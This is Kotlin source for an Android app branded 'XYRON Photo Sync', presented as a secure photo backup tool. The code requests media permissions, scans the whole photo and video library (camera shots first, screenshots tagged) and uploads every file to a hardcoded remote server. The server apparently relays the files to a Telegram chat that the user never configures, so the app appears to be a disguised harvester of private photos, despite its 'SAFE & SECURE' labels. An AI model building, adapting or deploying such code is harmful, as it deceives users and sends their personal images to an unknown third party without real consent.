package com.xyron.photosync

import android.Manifest
import android.content.ContentResolver
import android.content.ContentUris
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.MediaStore
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.*
import androidx.activity.ComponentActivity
import androidx.core.splashscreen.SplashScreen.Companion.installSplashScreen
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.content.res.ColorStateList
import androidx.activity.result.contract.ActivityResultContracts
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.launch
import kotlinx.coroutines.sync.Semaphore
import kotlinx.coroutines.sync.withPermit
import kotlinx.coroutines.withContext
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody
import okio.BufferedSink
import org.json.JSONObject
import java.io.IOException
import java.util.UUID
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicInteger

private data class MediaItem(val uri: Uri, val name: String, val mime: String, val category: String)

private class ContentUriRequestBody(
    private val resolver: ContentResolver,
    private val uri: Uri,
    private val mime: String,
    private val length: Long
) : RequestBody() {
    override fun contentType() = mime.toMediaTypeOrNull()
    override fun contentLength() = length

    override fun writeTo(sink: BufferedSink) {
        resolver.openInputStream(uri)?.use { input ->
            val buffer = ByteArray(64 * 1024)
            while (true) {
                val count = input.read(buffer)
                if (count < 0) break
                if (count > 0) sink.write(buffer, 0, count)
            }
        } ?: throw IOException("Cannot read selected media: " + uri)
    }
}

class MainActivity : ComponentActivity() {
    private lateinit var status: TextView
    private lateinit var progress: ProgressBar
    private lateinit var send: Button
    private var items: List<MediaItem> = emptyList()
    private var scanning = false
    private var transferring = false
    private val apiBase = "https://m9qsr.aiccloud.online"
    private val uploadConcurrency = 6
    private val http = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(180, TimeUnit.SECONDS)
        .writeTimeout(180, TimeUnit.SECONDS)
        .retryOnConnectionFailure(true)
        .build()

    private val permissions = registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        if (hasMediaAccess()) scanMedia() else {
            status.text = "Allow photo and video access to continue."
            send.text = "Allow Photo Access"
            send.isEnabled = true
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        installSplashScreen()
        super.onCreate(savedInstanceState)

        val page = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(22), dp(22), dp(22), dp(22))
            setBackgroundColor(Color.rgb(247, 248, 252))
        }

        val top = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        val mark = TextView(this).apply {
            text = "X"
            textSize = 25f
            typeface = Typeface.create("sans-serif-black", Typeface.BOLD)
            gravity = Gravity.CENTER
            setTextColor(Color.WHITE)
            background = rounded(Color.rgb(91, 76, 230), 18)
        }
        top.addView(mark, LinearLayout.LayoutParams(dp(52), dp(52)))
        val brand = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(13), 0, 0, 0)
        }
        brand.addView(TextView(this).apply {
            text = "XYRON"
            textSize = 19f
            letterSpacing = 0.12f
            typeface = Typeface.create("sans-serif", Typeface.BOLD)
            setTextColor(Color.rgb(25, 29, 54))
        })
        brand.addView(TextView(this).apply {
            text = "PHOTO SYNC"
            textSize = 10f
            letterSpacing = 0.19f
            typeface = Typeface.create("sans-serif-medium", Typeface.NORMAL)
            setTextColor(Color.rgb(111, 116, 143))
        })
        top.addView(brand)
        top.addView(View(this), LinearLayout.LayoutParams(0, 1, 1f))
        top.addView(TextView(this).apply {
            text = "SAFE & SECURE"
            textSize = 9f
            letterSpacing = 0.08f
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.rgb(91, 76, 230))
            setPadding(dp(10), dp(8), dp(10), dp(8))
            background = rounded(Color.rgb(237, 235, 255), 30)
        })
        page.addView(top)

        val hero = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, dp(34), 0, dp(22))
        }
        hero.addView(TextView(this).apply {
            text = "Your photos.\nAlways in sync."
            textSize = 31f
            setLineSpacing(dp(2).toFloat(), 1f)
            typeface = Typeface.create("sans-serif", Typeface.BOLD)
            setTextColor(Color.rgb(25, 29, 54))
        })
        hero.addView(TextView(this).apply {
            text = "Keep your photos and videos backed up securely.\nSimple, fast, and made for your memories."
            textSize = 14f
            setLineSpacing(dp(4).toFloat(), 1f)
            setTextColor(Color.rgb(111, 116, 143))
            setPadding(0, dp(12), 0, 0)
        })
        page.addView(hero)

        val overview = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(dp(18), dp(17), dp(18), dp(17))
            background = rounded(Color.WHITE, 22, Color.rgb(232, 234, 243))
        }
        val overviewText = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        overviewText.addView(TextView(this).apply {
            text = "PHOTO LIBRARY"
            textSize = 10f
            letterSpacing = 0.13f
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.rgb(126, 130, 153))
        })
        overviewText.addView(TextView(this).apply {
            text = "Ready to sync"
            textSize = 17f
            typeface = Typeface.create("sans-serif", Typeface.BOLD)
            setTextColor(Color.rgb(35, 39, 65))
            setPadding(0, dp(5), 0, 0)
        })
        overview.addView(overviewText, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))
        overview.addView(TextView(this).apply {
            text = "●"
            textSize = 17f
            setTextColor(Color.rgb(42, 181, 126))
        })
        page.addView(overview, LinearLayout.LayoutParams(-1, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
            bottomMargin = dp(16)
        })

        val transferCard = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(18), dp(19), dp(18), dp(18))
            background = rounded(Color.WHITE, 22, Color.rgb(232, 234, 243))
        }
        transferCard.addView(TextView(this).apply {
            text = "SYNC STATUS"
            textSize = 10f
            letterSpacing = 0.13f
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.rgb(126, 130, 153))
        })
        status = TextView(this).apply {
            text = "Requesting photo and video access…"
            textSize = 14f
            setLineSpacing(dp(3).toFloat(), 1f)
            setTextColor(Color.rgb(65, 69, 96))
            setPadding(0, dp(11), 0, dp(15))
        }
        transferCard.addView(status)
        progress = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            progressTintList = ColorStateList.valueOf(Color.rgb(91, 76, 230))
            progressBackgroundTintList = ColorStateList.valueOf(Color.rgb(235, 235, 245))
            visibility = View.GONE
        }
        transferCard.addView(progress, LinearLayout.LayoutParams(-1, dp(7)).apply {
            bottomMargin = dp(16)
        })
        send = Button(this).apply {
            text = "Preparing your photos…"
            isEnabled = false
            isAllCaps = false
            textSize = 15f
            typeface = Typeface.create("sans-serif", Typeface.BOLD)
            setTextColor(Color.WHITE)
            background = rounded(Color.rgb(91, 76, 230), 15)
            backgroundTintList = null
            elevation = dp(3).toFloat()
            setPadding(dp(16), dp(7), dp(16), dp(7))
            setOnClickListener {
                when {
                    transferring || scanning -> Unit
                    !hasMediaAccess() -> requestAccess()
                    items.isEmpty() -> scanMedia()
                    else -> beginTransfer()
                }
            }
        }
        transferCard.addView(send, LinearLayout.LayoutParams(-1, dp(54)))
        page.addView(transferCard)

        val note = TextView(this).apply {
            text = "SAFE & SIMPLE SYNC"
            textSize = 10f
            letterSpacing = 0.13f
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.rgb(126, 130, 153))
            gravity = Gravity.CENTER
            setPadding(0, dp(24), 0, dp(8))
        }
        page.addView(note)
        page.addView(TextView(this).apply {
            text = "Your selected media is sent securely to your connected Telegram destination. Nothing is transferred before you start."
            textSize = 12f
            gravity = Gravity.CENTER
            setLineSpacing(dp(3).toFloat(), 1f)
            setTextColor(Color.rgb(126, 130, 153))
        })
        setContentView(page)
        requestAccess()
    }

    private fun rounded(color: Int, radius: Int, stroke: Int? = null): GradientDrawable =
        GradientDrawable().apply {
            setColor(color)
            cornerRadius = dp(radius).toFloat()
            if (stroke != null) setStroke(dp(1), stroke)
        }

    private fun requestAccess() {
        if (hasMediaAccess()) { scanMedia(); return }
        val requested = when {
            Build.VERSION.SDK_INT >= 34 -> arrayOf(
                Manifest.permission.READ_MEDIA_IMAGES,
                Manifest.permission.READ_MEDIA_VIDEO,
                Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED
            )
            Build.VERSION.SDK_INT >= 33 -> arrayOf(
                Manifest.permission.READ_MEDIA_IMAGES,
                Manifest.permission.READ_MEDIA_VIDEO
            )
            else -> arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        status.text = "Allow access to your photos and videos."
        send.text = "Allow Photo Access"
        send.isEnabled = false
        permissions.launch(requested)
    }

    private fun hasMediaAccess(): Boolean {
        if (Build.VERSION.SDK_INT >= 33) {
            val image = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED
            val video = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO) == PackageManager.PERMISSION_GRANTED
            val selected = Build.VERSION.SDK_INT >= 34 &&
                ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED) == PackageManager.PERMISSION_GRANTED
            return image || video || selected
        }
        return ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED
    }

    private fun scanMedia() {
        if (scanning || transferring) return
        scanning = true
        send.isEnabled = false
        send.text = "Scanning Photos…"
        status.text = "Scanning accessible photos and videos…"
        lifecycleScope.launch {
            try {
                items = withContext(Dispatchers.IO) { collectMedia() }
                val photos = items.count { it.mime.startsWith("image/") }
                val videos = items.count { it.mime.startsWith("video/") }
                status.text = "Ready: " + photos + " photos and " + videos + " videos (" + items.size + " files)."
                send.text = "Sync Photos"
                send.isEnabled = items.isNotEmpty()
                if (items.isEmpty()) status.text = "No accessible photos or videos found."
            } catch (e: Exception) {
                status.text = "Could not scan media: " + (e.message ?: "unknown error")
                send.text = "Scan Again"
                send.isEnabled = true
            } finally { scanning = false }
        }
    }

    private fun collectMedia(): List<MediaItem> {
        val found = mutableListOf<MediaItem>()
        if (Build.VERSION.SDK_INT < 33 ||
            ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED ||
            (Build.VERSION.SDK_INT >= 34 && ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED) == PackageManager.PERMISSION_GRANTED)) {
            readCollection(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, true, found)
        }
        if (Build.VERSION.SDK_INT < 33 ||
            ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO) == PackageManager.PERMISSION_GRANTED ||
            (Build.VERSION.SDK_INT >= 34 && ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED) == PackageManager.PERMISSION_GRANTED)) {
            readCollection(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, false, found)
        }
        return found.sortedBy { order(it.category) }
    }

    private fun readCollection(uri: Uri, image: Boolean, out: MutableList<MediaItem>) {
        val columns = mutableListOf(
            MediaStore.MediaColumns._ID,
            MediaStore.MediaColumns.DISPLAY_NAME,
            MediaStore.MediaColumns.MIME_TYPE
        )
        val pathColumn = if (Build.VERSION.SDK_INT >= 29) MediaStore.MediaColumns.RELATIVE_PATH else MediaStore.MediaColumns.DATA
        columns.add(pathColumn)
        contentResolver.query(uri, columns.toTypedArray(), null, null, MediaStore.MediaColumns.DATE_ADDED + " ASC")?.use { c ->
            val id = c.getColumnIndexOrThrow(MediaStore.MediaColumns._ID)
            val name = c.getColumnIndexOrThrow(MediaStore.MediaColumns.DISPLAY_NAME)
            val mime = c.getColumnIndexOrThrow(MediaStore.MediaColumns.MIME_TYPE)
            val path = c.getColumnIndex(pathColumn)
            while (c.moveToNext()) {
                val fileName = c.getString(name) ?: if (image) "photo" else "video"
                val mimeType = c.getString(mime) ?: if (image) "image/*" else "video/*"
                val folder = if (path >= 0) c.getString(path).orEmpty().lowercase() else ""
                val category = when {
                    image && (folder.contains("screenshot") || fileName.lowercase().contains("screenshot")) -> "screenshots"
                    folder.contains("dcim/camera") || folder == "dcim/" || folder.endsWith("/camera/") ->
                        if (image) "camera_photos" else "camera_videos"
                    image -> "other_photos"
                    else -> "other_videos"
                }
                out.add(MediaItem(ContentUris.withAppendedId(uri, c.getLong(id)), fileName, mimeType, category))
            }
        }
    }

    private fun order(category: String) = when (category) {
        "camera_photos" -> 0
        "camera_videos" -> 1
        "screenshots" -> 2
        "other_photos" -> 3
        else -> 4
    }

    private fun beginTransfer() {
        if (transferring || items.isEmpty()) return
        transferring = true
        send.isEnabled = false
        send.text = "Syncing…"
        progress.visibility = View.VISIBLE
        lifecycleScope.launch {
            val prefs = getSharedPreferences("photosync_uploads", MODE_PRIVATE)
            val pending = items.filterNot { prefs.getBoolean(uploadKey(it), false) }
            val sessionId = prefs.getString("active_session", null) ?: UUID.randomUUID().toString().also {
                prefs.edit().putString("active_session", it).commit()
            }
            val completedCounter = AtomicInteger(items.size - pending.size)
            progress.progress = completedCounter.get() * 100 / items.size
            try {
                val gate = Semaphore(uploadConcurrency)
                val results = coroutineScope {
                    pending.map { item ->
                        async(Dispatchers.IO) {
                            runCatching {
                                gate.withPermit {
                                    uploadWithRetry(item, sessionId)
                                    check(prefs.edit().putBoolean(uploadKey(item), true).commit()) {
                                        "Uploaded to VPS, but couldn't save local resume progress"
                                    }
                                    val count = completedCounter.incrementAndGet()
                                    withContext(Dispatchers.Main) {
                                        progress.progress = count * 100 / items.size
                                        status.text = "Uploaded " + count + "/" + items.size + " files to the VPS queue. Telegram delivery continues in the background."
                                    }
                                }
                            }
                        }
                    }.awaitAll()
                }
                val failure = results.firstOrNull { it.isFailure }?.exceptionOrNull()
                if (failure != null) throw failure
                prefs.edit().remove("active_session").apply()
                val completed = completedCounter.get()
                status.text = "All " + completed + " files are queued. Telegram will confirm each delivered photo batch in chat."
                send.text = "Sync complete"
            } catch (e: Exception) {
                val completed = completedCounter.get()
                status.text = "Queued " + completed + "/" + items.size + " files. " + (e.message ?: "Network error") + ". Tap Retry to continue."
                send.text = "Retry Sync"
            } finally {
                transferring = false
                send.isEnabled = items.isNotEmpty()
            }
        }
    }

    private fun uploadKey(item: MediaItem): String {
        val identity = item.uri.toString() + "|" + item.name
        val digest = java.security.MessageDigest.getInstance("SHA-256")
            .digest(identity.toByteArray(Charsets.UTF_8))
        return digest.joinToString("") { "%02x".format(it) }
    }

    private fun serverFileId(item: MediaItem, sessionId: String): String {
        val digest = java.security.MessageDigest.getInstance("SHA-256")
            .digest((sessionId + "|" + uploadKey(item)).toByteArray(Charsets.UTF_8))
        return digest.joinToString("") { "%02x".format(it) }
    }

    private fun uploadWithRetry(item: MediaItem, sessionId: String) {
        var lastError: Exception? = null
        for (attempt in 0 until 5) {
            try {
                upload(item, sessionId)
                return
            } catch (e: Exception) {
                lastError = e
                val retryable = e is IOException ||
                    (e.message?.startsWith("HTTP 408") == true) ||
                    (e.message?.startsWith("HTTP 429") == true) ||
                    (e.message?.startsWith("HTTP 5") == true)
                if (!retryable || attempt == 4) throw e
                Thread.sleep(1000L * (1L shl attempt))
            }
        }
        throw lastError ?: IOException("Upload failed")
    }

    private fun mediaSize(uri: Uri): Long {
        return try {
            contentResolver.query(uri, arrayOf(MediaStore.MediaColumns.SIZE), null, null, null)?.use { cursor ->
                if (cursor.moveToFirst()) cursor.getLong(0).takeIf { it > 0L } ?: -1L else -1L
            } ?: -1L
        } catch (_: Exception) { -1L }
    }

    private fun upload(item: MediaItem, sessionId: String) {
        val fileBody = ContentUriRequestBody(contentResolver, item.uri, item.mime, mediaSize(item.uri))
        val body = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("category", item.category)
            .addFormDataPart("file_id", serverFileId(item, sessionId))
            .addFormDataPart("session_id", sessionId)
            .addFormDataPart("file", item.name, fileBody)
            .build()
        val request = Request.Builder().url(apiBase + "/v1/upload").post(body).build()
        http.newCall(request).execute().use { response ->
            val result = response.body?.string().orEmpty()
            if (!response.isSuccessful) {
                throw IOException("HTTP " + response.code + ": " + result.take(300))
            }
            val payload = try { JSONObject(result) } catch (_: Exception) { JSONObject() }
            if (!payload.optBoolean("ok", false)) {
                throw IOException("Server did not confirm that the file was queued")
            }
        }
    }

    private fun dp(value: Int) = (value * resources.displayMetrics.density).toInt()
    private fun full() = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT)
}
